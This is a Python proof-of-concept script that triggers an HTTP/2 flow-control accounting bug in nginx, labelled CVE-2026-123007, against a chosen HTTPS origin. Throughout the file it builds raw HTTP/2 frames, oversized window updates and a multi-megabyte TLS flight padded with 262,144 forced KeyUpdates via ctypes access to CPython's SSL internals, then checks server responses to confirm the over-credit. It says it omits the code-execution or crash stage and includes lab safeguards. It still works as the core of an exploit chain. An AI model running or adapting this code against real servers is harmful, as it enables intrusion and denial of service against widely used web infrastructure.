#!/usr/bin/env python3
"""Prove the nginx HTTP/2 accounting error without the RCE/crash suffix."""

import argparse
import ctypes
from dataclasses import dataclass
import json
import select
import socket
import ssl
import sys
import time
from urllib.parse import urlsplit


MAX_WINDOW = 0x7FFFFFFF
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"
DATA, HEADERS, RST_STREAM, SETTINGS, PING, GOAWAY, WINDOW_UPDATE = 0, 1, 3, 4, 6, 7, 8
END_STREAM, ACK, END_HEADERS = 1, 1, 4
FLOW_CONTROL_ERROR = 3
PUBLIC_BODY_BYTES = 896
FLIGHT_PLAINTEXT_BYTES = 7340032
KEY_UPDATES = 262144
MAX_RECEIVED_BYTES = 1024 * 1024
MAX_CIPHERTEXT_BYTES = 64 * 1024 * 1024
SYNC = b"N2R-SYNC"


class OracleNotObserved(RuntimeError):
    pass


@dataclass(frozen=True)
class Origin:
    host: str
    port: int
    authority: str


@dataclass(frozen=True)
class Frame:
    kind: int
    flags: int
    stream: int
    payload: bytes


def parse_origin(value):
    parsed = urlsplit(value)
    if (parsed.scheme != "https" or not parsed.hostname
            or parsed.username is not None or parsed.password is not None
            or parsed.path not in ("", "/", "/index.html")
            or parsed.query or parsed.fragment):
        raise ValueError("use one HTTPS origin serving /index.html")
    port = 443 if parsed.port is None else parsed.port
    if not 1 <= port <= 65535:
        raise ValueError("invalid port")
    if ":" in parsed.hostname:
        raise ValueError("this calibrated probe requires an IPv4 endpoint")
    authority = parsed.hostname if port == 443 else f"{parsed.hostname}:{port}"
    return Origin(parsed.hostname, port, authority)


def frame(kind, flags, stream, payload=b""):
    if not 0 <= len(payload) <= 0xFFFFFF or not 0 <= stream <= MAX_WINDOW:
        raise ValueError("invalid HTTP/2 frame dimensions")
    return (len(payload).to_bytes(3, "big") + bytes((kind, flags))
            + stream.to_bytes(4, "big") + payload)


def hpack_integer(value, bits, mask=0):
    maximum = (1 << bits) - 1
    if value < maximum:
        return bytes((mask | value,))
    encoded = bytearray((mask | maximum,))
    value -= maximum
    while value >= 128:
        encoded.append((value & 127) | 128)
        value >>= 7
    return bytes(encoded) + bytes((value,))


def literal(name, value):
    encoded = value.encode("ascii")
    return hpack_integer(name, 4) + hpack_integer(len(encoded), 7) + encoded


def request(stream, authority, extra=b""):
    return frame(HEADERS, END_STREAM | END_HEADERS, stream,
                 b"\x82\x87" + literal(1, authority)
                 + literal(4, "/index.html") + extra)


def setting(value):
    return frame(SETTINGS, 0, 0, b"\x00\x04" + value.to_bytes(4, "big"))


def update(stream, value):
    return frame(WINDOW_UPDATE, 0, stream, value.to_bytes(4, "big"))


def check_runtime():
    if (sys.platform != "linux" or sys.implementation.name != "cpython"
            or sys.version_info[:2] != (3, 10)
            or ctypes.sizeof(ctypes.c_void_p) != 8
            or ssl.OPENSSL_VERSION_INFO[0] != 3):
        raise RuntimeError("use the pinned 64-bit Linux CPython 3.10 image")


class Connection:
    def __init__(self, origin, insecure, verbose=False):
        self.frames = []
        self.buffer = bytearray()
        self.received_bytes = 0
        self.verbose = verbose
        self.raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            self.raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_MAXSEG, 1460)
            self.set_receive_window(262144)
            self.raw.settimeout(10)
            self.raw.connect((origin.host, origin.port))
            self.incoming, self.outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            context.minimum_version = context.maximum_version = ssl.TLSVersion.TLSv1_3
            context.set_alpn_protocols(["h2"])
            self.tls = context.wrap_bio(self.incoming, self.outgoing,
                                        server_hostname=origin.host)
            while True:
                try:
                    self.tls.do_handshake()
                    self.flush()
                    break
                except ssl.SSLWantReadError:
                    self.flush()
                    ciphertext = self.raw.recv(262144)
                    if not ciphertext:
                        raise RuntimeError("connection closed during TLS handshake")
                    self.incoming.write(ciphertext)
            if self.tls.selected_alpn_protocol() != "h2":
                raise RuntimeError("the endpoint did not negotiate HTTP/2")
        except BaseException:
            self.raw.close()
            raise

    def close(self):
        self.raw.close()

    def report(self, message):
        if self.verbose:
            print(message, file=sys.stderr, flush=True)

    def set_receive_window(self, size):
        self.raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, size)
        self.raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, size)

    def flush(self):
        ciphertext = self.outgoing.read()
        if ciphertext:
            self.raw.sendall(ciphertext)

    def encrypt(self, plaintext):
        remaining = memoryview(plaintext)
        while remaining:
            remaining = remaining[self.tls.write(remaining):]

    def send(self, plaintext):
        self.encrypt(plaintext)
        self.flush()

    def remember(self, plaintext):
        self.received_bytes += len(plaintext)
        if self.received_bytes > MAX_RECEIVED_BYTES:
            raise RuntimeError("server output exceeds the calibrated probe limit")
        self.buffer.extend(plaintext)
        while len(self.buffer) >= 9:
            length = int.from_bytes(self.buffer[:3], "big")
            if len(self.buffer) < 9 + length:
                break
            self.frames.append(Frame(
                self.buffer[3], self.buffer[4],
                int.from_bytes(self.buffer[5:9], "big") & MAX_WINDOW,
                bytes(self.buffer[9:9 + length])))
            del self.buffer[:9 + length]

    def consume_pending(self):
        while True:
            try:
                plaintext = self.tls.read(262144)
                if not plaintext:
                    return False
                self.remember(plaintext)
            except ssl.SSLWantReadError:
                return True
            except ssl.SSLZeroReturnError:
                return False

    def drain(self, seconds):
        deadline = time.monotonic() + seconds
        self.raw.settimeout(0.25)
        while time.monotonic() < deadline:
            if not self.consume_pending():
                return False
            self.flush()
            try:
                ciphertext = self.raw.recv(262144)
                if not ciphertext:
                    return False
                self.incoming.write(ciphertext)
            except socket.timeout:
                continue
        return True

    def send_prepared_flight(self, plaintext):
        started = time.monotonic()
        self.encrypt(plaintext)
        flight = bytearray(self.outgoing.read())
        application_boundary = len(flight)
        libssl = ctypes.CDLL("libssl.so.3")
        libssl.SSL_key_update.argtypes = (ctypes.c_void_p, ctypes.c_int)
        libssl.SSL_do_handshake.argtypes = (ctypes.c_void_p,)
        handle = ctypes.c_void_p(
            ctypes.c_void_p.from_address(id(self.tls._sslobj) + 24).value)
        if not handle.value:
            raise RuntimeError("could not locate the pinned CPython SSL handle")
        for unused_index in range(KEY_UPDATES):
            if (libssl.SSL_key_update(handle, 1) != 1
                    or libssl.SSL_do_handshake(handle) != 1):
                raise RuntimeError("TLS KeyUpdate failed")
            flight.extend(self.outgoing.read())
        if len(flight) > MAX_CIPHERTEXT_BYTES:
            raise RuntimeError("prepared flight exceeds the probe limit")
        self.report(f"Prepared {len(flight)} TLS bytes in {time.monotonic() - started:.1f}s")
        self.transmit_flight(flight, application_boundary)

    def collect_after_send_error(self):
        self.raw.settimeout(0.25)
        deadline = time.monotonic() + 2
        try:
            while time.monotonic() < deadline:
                ciphertext = self.raw.recv(262144)
                if not ciphertext:
                    break
                if self.incoming.pending + len(ciphertext) > MAX_CIPHERTEXT_BYTES:
                    raise RuntimeError("peer TLS output exceeds the probe limit")
                self.incoming.write(ciphertext)
        except OSError:
            pass
        try:
            self.consume_pending()
        except OSError:
            pass
        rejection = goaway_error(self.frames)
        if rejection is not None:
            raise OracleNotObserved(f"server rejected the accounting flight: GOAWAY error={rejection}")

    def transmit_flight(self, flight, application_boundary):
        remaining = memoryview(flight)
        sent_bytes = 0
        received_ciphertext = 0
        receive_after = None
        receive_enabled = False
        deadline = time.monotonic() + 120
        self.raw.setblocking(False)
        try:
            while remaining:
                now = time.monotonic()
                if now >= deadline:
                    raise TimeoutError("prepared TLS flight did not complete in 120 seconds")
                if receive_after is None and sent_bytes >= application_boundary:
                    receive_after = now + 5
                if not receive_enabled and receive_after is not None and now >= receive_after:
                    self.set_receive_window(262144)
                    receive_enabled = True
                readable, writable, unused_exceptional = select.select(
                    [self.raw] if receive_enabled else [], [self.raw], [], 0.25)
                if readable:
                    try:
                        ciphertext = self.raw.recv(262144)
                    except BlockingIOError:
                        ciphertext = None
                    if ciphertext == b"":
                        raise ConnectionResetError("peer closed during the accounting flight")
                    if ciphertext:
                        received_ciphertext += len(ciphertext)
                        if received_ciphertext > MAX_CIPHERTEXT_BYTES:
                            raise RuntimeError("peer TLS output exceeds the probe limit")
                        self.incoming.write(ciphertext)
                if writable:
                    try:
                        written = self.raw.send(remaining[:1024 * 1024])
                    except BlockingIOError:
                        continue
                    if not written:
                        raise ConnectionResetError("peer closed during the accounting flight")
                    sent_bytes += written
                    remaining = remaining[written:]
        except OSError:
            self.collect_after_send_error()
            raise
        finally:
            self.raw.settimeout(10)
        self.report(f"Sent accounting flight; buffered {received_ciphertext} peer TLS bytes")


def body_for(frames, stream):
    return b"".join(item.payload for item in frames
                    if item.kind == DATA and item.stream == stream)


def goaway_error(frames):
    errors = [int.from_bytes(item.payload[4:8], "big") for item in frames
              if item.kind == GOAWAY and item.stream == 0 and len(item.payload) >= 8]
    return errors[-1] if errors else None


def accounting_flight(authority):
    event = (update(0, 1792) + update(0, MAX_WINDOW)
             + update(149, MAX_WINDOW - 1) + update(151, MAX_WINDOW - 1)
             + setting(2) + update(0, MAX_WINDOW) + setting(65535)
             + request(155, authority, literal(50, "bytes=0-9")))
    head = (literal(2, "HEAD") + b"\x87" + literal(1, authority)
            + literal(4, "/index.html"))
    padding_bytes = FLIGHT_PLAINTEXT_BYTES - len(event) - 9 - len(head)
    if padding_bytes < 0:
        raise ValueError("origin is too long for the calibrated flight")
    return frame(HEADERS, END_STREAM | END_HEADERS, 153,
                 b"\x20" * padding_bytes + head) + event


def check_accounting_oracle(frames):
    resets = {item.stream: int.from_bytes(item.payload, "big")
              for item in frames if item.kind == RST_STREAM
              and item.stream in (149, 151) and len(item.payload) == 4}
    release = [item for item in frames if item.kind == DATA and item.stream == 155]
    public_body = body_for(frames, 1)
    if resets != {149: FLOW_CONTROL_ERROR, 151: FLOW_CONTROL_ERROR}:
        raise OracleNotObserved(f"reset oracle not observed: {resets}")
    if (len(public_body) != PUBLIC_BODY_BYTES or not release
            or not release[-1].flags & END_STREAM
            or b"".join(item.payload for item in release) != public_body[:10]):
        raise OracleNotObserved("ten-byte release oracle not observed")
    return {"reset_streams": sorted(resets), "released_bytes": 10}


def run_probe(origin, insecure, verbose=False):
    check_runtime()
    connection = Connection(origin, insecure, verbose)
    try:
        connection.report("Measuring the public resource and consuming connection credit")
        connection.send(PREFACE + frame(SETTINGS, 0, 0,
                        b"\x00\x01\x00\x00\x00\x00\x00\x04\x00\x00\xff\xff"))
        connection.drain(1)
        connection.send(frame(SETTINGS, ACK, 0))
        connection.send(request(1, origin.authority) + request(3, origin.authority))
        connection.drain(2)
        first_body = body_for(connection.frames, 1)
        if (len(first_body) != PUBLIC_BODY_BYTES
                or body_for(connection.frames, 3) != first_body):
            raise RuntimeError("/index.html does not match the 896-byte calibration")
        connection.send(b"".join(request(stream, origin.authority)
                                 for stream in range(5, 147, 2))
                        + request(147, origin.authority, literal(50, "bytes=0-126")))
        connection.drain(2)
        consumed = sum(len(item.payload) for item in connection.frames
                       if item.kind == DATA and item.stream <= 147)
        if consumed != 65535:
            raise RuntimeError(f"initial connection window was not consumed: {consumed}")
        connection.report("Initial connection window consumed; preparing the accounting event")
        connection.set_receive_window(1024)
        connection.send(setting(0))
        time.sleep(0.05)
        connection.send(request(149, origin.authority) + request(151, origin.authority))
        time.sleep(0.05)
        connection.send(update(149, PUBLIC_BODY_BYTES) + update(151, PUBLIC_BODY_BYTES))
        time.sleep(0.05)
        connection.send_prepared_flight(accounting_flight(origin.authority))
        time.sleep(5)
        connection.set_receive_window(262144)
        connection.drain(30)
        rejection = goaway_error(connection.frames)
        if rejection is not None:
            raise OracleNotObserved(f"server rejected the accounting flight: GOAWAY error={rejection}")
        result = check_accounting_oracle(connection.frames)
        before_sync = len(connection.frames)
        connection.send(frame(PING, 0, 0, SYNC))
        alive = connection.drain(5)
        acknowledged = any(item.kind == PING and item.flags & ACK
                           and item.stream == 0 and item.payload == SYNC
                           for item in connection.frames[before_sync:])
        if not alive or not acknowledged:
            raise OracleNotObserved("fresh PING ACK not observed")
        return {"result": "accounting-overcredit-confirmed",
                "cve": "CVE-2026-123007", "origin": origin.authority,
                "ping_ack": True, **result}
    finally:
        connection.close()


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("target", help="one HTTPS origin with the calibrated /index.html")
    parser.add_argument("--insecure", action="store_true",
                        help="accept the disposable lab's self-signed certificate")
    parser.add_argument("--verbose", action="store_true",
                        help="write phase and transport diagnostics to stderr")
    arguments = parser.parse_args(argv)
    try:
        origin = parse_origin(arguments.target)
        result = run_probe(origin, arguments.insecure, arguments.verbose)
    except OracleNotObserved as error:
        print(json.dumps({"result": "not-confirmed", "reason": str(error)}))
        return 1
    except (OSError, RuntimeError, ValueError) as error:
        print(json.dumps({"result": "inconclusive", "reason": str(error)}))
        return 2
    print(json.dumps(result, sort_keys=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
